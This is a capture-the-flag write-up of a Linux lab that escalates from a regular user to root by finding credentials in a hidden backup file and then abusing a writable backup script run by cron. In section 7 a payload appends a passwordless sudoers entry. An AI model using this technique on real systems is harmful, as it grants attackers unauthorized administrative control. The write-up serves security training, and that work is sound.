# Linux Privilege Escalation - 2

## Objective

Perform privilege escalation in a Linux environment, starting from a regular user account and progressing to `root` access.

**Scenario:** CTF Lab  
**System:** Ubuntu 24.04 LTS  
**Main Vector:** Exposed credentials and exploitation of a backup script executed via Cron.

---

## 1. Initial Access via SSH

The lab provides credentials for initial access to the machine.

**Credentials:**

- **User:** `ctfplayer`
- **Password:** `ctfplayer2026`

Establishing an SSH connection:

```bash
ssh ctfplayer@<IP_MACHINE>
```

---

## 2. Enumeration of Hidden Directories and Files

During the enumeration of the home directory, we identified hidden files and directories.

Listing the contents:

```bash
ls -la
```

Among the directories found, we identified:

```text
.config/
```

Accessing the directory:

```bash
cd .config/app/
```

During the analysis, we found a hidden file:

```text
.credentials.bak
```

---

## 3. Identification of Exposed Credentials

Using the `cat` command, we read the credential backup file:

```bash
cat .credentials.bak
```

The file contained information related to an internal service, including a credential associated with the `sysadmin` user.

**Result:** Identification of credentials stored in a hidden file accessible to the initial user.

> Note: The password is partially hidden in the original evidence and should not be assumed.

---

## 4. Lateral Movement to sysadmin

Using the identified credential, we performed lateral movement to the `sysadmin` user.

```bash
su sysadmin
```

After successful authentication, we checked the available files:

```bash
cd ~
ls -la
```

We identified two relevant files:

```text
notes.txt
user.txt
```

### 4.1. First Flag Capture

We read the file:

```bash
cat user.txt
```

**Result:** First flag identified.

---

## 5. Analysis of notes.txt

During the analysis of the `notes.txt` file, we found information about the environment's infrastructure and administrative tasks.

```bash
cat notes.txt
```

Identified information:

- Automatic backup configuration.
- Review of script permissions in `/opt/scripts`.
- Verification of Cron execution.
- Logs recorded in `/var/log/backup.log`.
- Existence of an automatically executed backup.

The content also indicates that the backup runs automatically and warns against modifying the process without authorization.

---

## 6. Backup Mechanism Enumeration

Analysis of the obtained information revealed the following paths:

| Component | Location |
|---|---|
| Scripts directory | `/opt/scripts` |
| Backup script | `backup.py` |
| Scheduling | Cron |
| Log file | `/var/log/backup.log` |

The backup script represents an important point for analyzing permissions and automated task configurations.

### Investigation Points

- Identify the script owner.
- Check read and write permissions.
- Identify which user executes Cron.
- Analyze the script's contents.
- Check for potential integrity and privilege issues.

---

## 7. Privilege Escalation via Cron

In the scenario presented by the lab, the `backup.py` script is automatically executed by Cron.

The demonstrated exploitation consists of modifying the script's behavior to add the `sysadmin` user to the `/etc/sudoers` file, granting administrative privileges without requiring a password.

**Code presented in the lab:**

```python
import os

os.system("echo 'sysadmin ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers")
```

Execution depends on the user having write permission on the script and the automated process executing the code with sufficient privileges.

---

## 8. Root Access Validation

After the backup runs automatically, the lab instructs us to wait approximately one minute.

Then, verify the privileges:

```bash
sudo su
```

Validating the current user:

```bash
whoami
```

Expected result:

```text
root
```

**Result:** Privilege escalation completed in the lab environment.

---

## 9. Root Flag Capture

With privileged access, we read the file:

```bash
cat /root/root.txt
```

**Result:** Root flag identified.

---

## 10. Conclusion

Privilege escalation was possible due to a combination of two security weaknesses:

1. **Credential Exposure:** A backup file containing credentials accessible to the initial user.
2. **Inadequate Permissions on an Automated Task:** A backup script executed via Cron with higher privileges and the possibility of modification by the `sysadmin` user.

The combination of these factors allowed lateral movement and, subsequently, the acquisition of administrative privileges.

---

## 11. Vulnerabilities and Points of Attention

| Vulnerability | Impact |
|---|---|
| Credentials stored in an accessible file | Credential exposure |
| Insecure password storage | Account compromise |
| Inadequate script permissions | Possibility of privileged code execution |
| Cron executing scripts modifiable by regular users | Privilege escalation |
| Insecure sudoers configuration | Improper granting of administrative privileges |

## 12. Lessons Learned

- Hidden files must also be included in enumeration.
- Backups may store sensitive information.
- Discovered credentials must be analyzed in the context of their usage and permissions.
- Automatically executed scripts require special attention.
- Permission analysis is essential during Linux enumeration.
- Scheduled tasks can represent privilege escalation vectors.

---

**Category:** Linux Privilege Escalation  
**Techniques:** Credential Discovery, Lateral Movement, Cron Abuse, Sudo Misconfiguration  
**Result:** Root access obtained in the CTF lab.
